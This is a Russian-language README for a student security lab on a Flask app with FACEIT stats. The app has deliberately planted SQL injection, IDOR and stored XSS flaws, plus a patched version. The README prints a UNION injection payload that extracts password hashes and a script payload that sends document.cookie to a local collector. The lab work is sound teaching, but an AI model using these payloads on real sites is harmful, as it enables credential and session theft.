# Лабораторная работа 2

## Описание работы

Веб-приложение на Flask + SQLite, запускается на localhost:5000. По введённому
нику подтягивается статистика FACEIT (ELO, уровень) и CS-статистика, всё
сохраняется в локальную БД. Данные отображаются на дашборде пользователя и в
публичном лидерборде.

В работе представлены две версии приложения:

| Файл | Описание |
|---|---|
| `app.py` | версия с тремя уязвимостями |
| `app_fixed.py` | та же программа с исправленными уязвимостями |

Построчная разница между версиями — в файле `patch.diff`.

Уязвимости демонстрируются скриптами:

| Скрипт | Что показывает |
|---|---|
| `script1.py` | SQL-инъекция |
| `script2.py` | IDOR (доступ к чужому профилю) |
| `script3.py` | stored XSS с последующим угоном сессии |

## Установка и запуск

```bash
pip install -r requirements.txt
python3 app.py
# или
python3 app_fixed.py
```

Пока приложение работает, в другом терминале

```bash
python3 script1.py
python3 script2.py
python3 script3.py
```

## Маршруты

- `/register`, `/login`, `/logout` — регистрация и вход. Сессии собственные,
  через таблицу `sessions` и cookie; `flask.session` не используется.
- `/auth/steam` — вход через Steam (OpenID 2.0). Пользователь перенаправляется
  на настоящий steamcommunity.com, пароль через сервер приложения не проходит,
  ответ проверяется через `check_authentication`.
- `/dashboard` — список игроков текущего пользователя и добавление нового
  по нику (`/track`).
- `/player/<id>` — карточка игрока: статистика и заметка.
- `/leaderboard` — общий список всех игроков с поиском по нику.

Данные FACEIT получаются по цепочке: сначала попытка спарсить публичную
страницу профиля (без API-ключа), затем официальный API (если ключ указан в
коде), и только если оба способа не сработали — заглушка, чтобы приложение
не падало. Какой источник сработал, видно по бейджу на карточке игрока.
CS-статистика всегда заглушка: у csstats.gg нет официального API.

Пример вывода при запуске всех трёх скриптов против `app.py`:

```
SQL-инъекция (/leaderboard?q=)
[+] создан тестовый пользователь 'sqli_victim_jxlndk'
[+] через ?q= вытащены логин+хэш пароля из таблицы users

IDOR (/player/<id>)
[+] 'жертва' idor_victim_3ld2cq добавила свой приватный профиль
[+] без логина открыт чужой профиль id=2
[+] без логина изменена чужая заметка

Stored XSS -> угон сессии
[+] через IDOR payload записан в заметку жертвы
[+] лидерборд отдаёт payload без экранирования
[+] коллектор атакующего поймал cookie жертвы
[+] зашли в /dashboard жертвы, не зная её пароля
```

Те же скрипты против `app_fixed.py` завершаются на `[-] ... приложение,
похоже, уже пропатчено` — проверено прогоном.

## Скрипты

### script1.py — SQL-инъекция

Скрипт регистрирует тестового пользователя, добавляет ему профиль и
отправляет в параметр `?q=` UNION-инъекцию:

```sql
' UNION SELECT username, 0, 0, password_hash FROM users --
```

Запрос на `/leaderboard` собирается через f-string
(`WHERE nickname LIKE '%{q}%'`), поэтому инъекция проходит: вместо списка
игроков возвращаются логин и хэш пароля из таблицы `users`. Скрипт печатает
их в консоль.

### script2.py — IDOR

Регистрирует «жертву», которая добавляет свой профиль. Атакующий не
залогинен и id записи не знает — перебирает `/player/1..60`, пока не найдёт
чужой профиль по тексту ответа. Затем так же без логина отправляет
`POST /player/<id>/note` и изменяет чужую заметку: владелец записи нигде
не проверяется.

### script3.py — stored XSS и угон сессии

Скрипт записывает в чужую заметку payload
`<script>fetch('http://127.0.0.1:8765/steal?c='+document.cookie)</script>`
и проверяет, что `/leaderboard` отдаёт его без экранирования.


## Исправления

**SQL-инъекция.** Запрос на `/leaderboard` переписан на параметризованный:
`WHERE nickname LIKE ?`, значение передаётся отдельным параметром. `q`
больше не может влиять на структуру SQL.

**IDOR.** На `/player/<id>` и `/player/<id>/note` добавлен `@login_required`
и условие `AND owner_id = ?` прямо в запрос. Чужая запись просто не
находится. Возвращается 404, а не 403: иначе по коду ответа можно было бы
узнать, что запись с таким id существует у кого-то другого.

**Stored XSS.** Убран `|safe` в шаблоне лидерборда — Jinja2 снова экранирует
вывод. Дополнительно на `auth_token` выставлены `httponly=True` и
`samesite="Lax"`: если где-то ещё найдётся XSS, прочитать cookie через
`document.cookie` не получится.

Скриншоты работы программы
Функционал
<img width="1099" height="1048" alt="405" src="https://github.com/user-attachments/assets/33dc2f67-7f47-4569-a5aa-0bc0b2cb9f0d" />
<img width="791" height="537" alt="409" src="https://github.com/user-attachments/assets/11a2f45a-dccd-4f80-99a7-9613817e9362" />
<img width="2560" height="1380" alt="408" src="https://github.com/user-attachments/assets/4a39e3a2-af84-4f65-941f-59e8ba63e18b" />
<img width="1399" height="739" alt="407" src="https://github.com/user-attachments/assets/8fc9ec72-eb10-4682-b487-103e18fee84d" />
<img width="2560" height="1380" alt="406" src="https://github.com/user-attachments/assets/a6abb7bd-b54e-4510-a08b-a70a4137b7e3" />

Пример работы без патчей

Скрипт 1
<img width="2415" height="823" alt="413" src="https://github.com/user-attachments/assets/fa84d81f-cc45-4893-8468-501d8e725922" />
Скрипт 2
<img width="2422" height="739" alt="414" src="https://github.com/user-attachments/assets/08cb4163-7dcc-46bb-905a-cf81fc989b23" />
Скрипт 3
<img width="2425" height="754" alt="415" src="https://github.com/user-attachments/assets/5bb4cb73-6cde-4df8-933f-566d238e9b4d" />

Пример работы после патчей
Скрипт 1
<img width="2470" height="823" alt="416" src="https://github.com/user-attachments/assets/e2fb2e57-a9a5-4751-b28a-eb38b5dabada" />
Скрипт 2
<img width="2511" height="854" alt="417" src="https://github.com/user-attachments/assets/644396c1-d91e-4df7-8dc0-b693e9f9f0fb" />
Скрипт 3
<img width="2496" height="847" alt="418" src="https://github.com/user-attachments/assets/9439deb6-a7a4-4bb2-9f0e-eae8f7b9f75e" />
